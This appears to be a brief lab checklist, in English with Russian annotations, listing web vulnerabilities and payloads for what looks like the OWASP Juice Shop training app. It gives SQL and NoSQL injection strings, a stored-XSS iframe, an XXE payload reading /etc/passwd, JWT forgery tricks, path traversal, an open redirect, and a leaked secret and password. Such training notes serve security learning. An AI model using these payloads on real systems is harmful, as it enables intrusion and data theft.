# OWASP Injections

## SQL Injection
- Login: POST /rest/user/login, payload: ' OR 1=1--
- Search: GET /rest/products/search?q=')) UNION SELECT null,null,null,null,null,null,null,null,null--
- Product reviews: POST /rest/products/{id}/reviews

## XSS (Stored)
- Product reviews: поле message с пейлоадом <iframe src="javascript:alert(`xss`)">
- Customer feedback: поле comment

## IDOR
- Basket: GET /api/Basket/{id} с чужим ID
- Orders: GET /rest/order-history
- Addresses: GET /api/Address/{id}

## JWT Attacks
- JWT None algorithm: заголовок {"alg":"none"}
- Weak secret: "pa4qacea4VK9t9nGv7yZtwmj" (из кода)
- RSA key confusion: подмена алгоритма RS256 на HS256 с публичным ключом

## Path Traversal
- FTP directory: /ftp/ с ../ для выхода
- File upload: загрузка .pdf с двойным расширением
- Log files: /support/chat?socketId=... через ../../

## Sensitive Data Exposure
- /ftp/coupons_2013.md.bak
- /ftp/eastere.gg
- /ftp/incident-support.kdbx (пароль: MasterOfDesaster)
- /rest/user/whoami (раскрытие email)

## Security Misconfiguration
- /rest/admin/application-version
- /rest/admin/application-configuration
- /metrics (Prometheus)
- /swagger (API docs)
- /.well-known/security.txt

## XXE
- Complaints: загрузка XML с <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
- B2B API: POST /rest/2fa/status с XXE payload

## NoSQL Injection
- Login: {"$ne":null} вместо пароля
- Reviews: {"$gt":""} для обхода фильтрации

## Business Logic
- Negative quantity: POST /api/BasketItems/{id} с quantity=-100
- Forged review: подделка author через параметр в запросе

## Directory Listing
- /ftp/ показывает файлы
- /encryption/ показывает ключи

## Deprecated Package
- Используется старый sanitize-html с известной уязвимостью

## Error Handling
- /rest/qwertz (несуществующий endpoint раскрывает стек)
- /redirect/to?url=javascript:alert(1)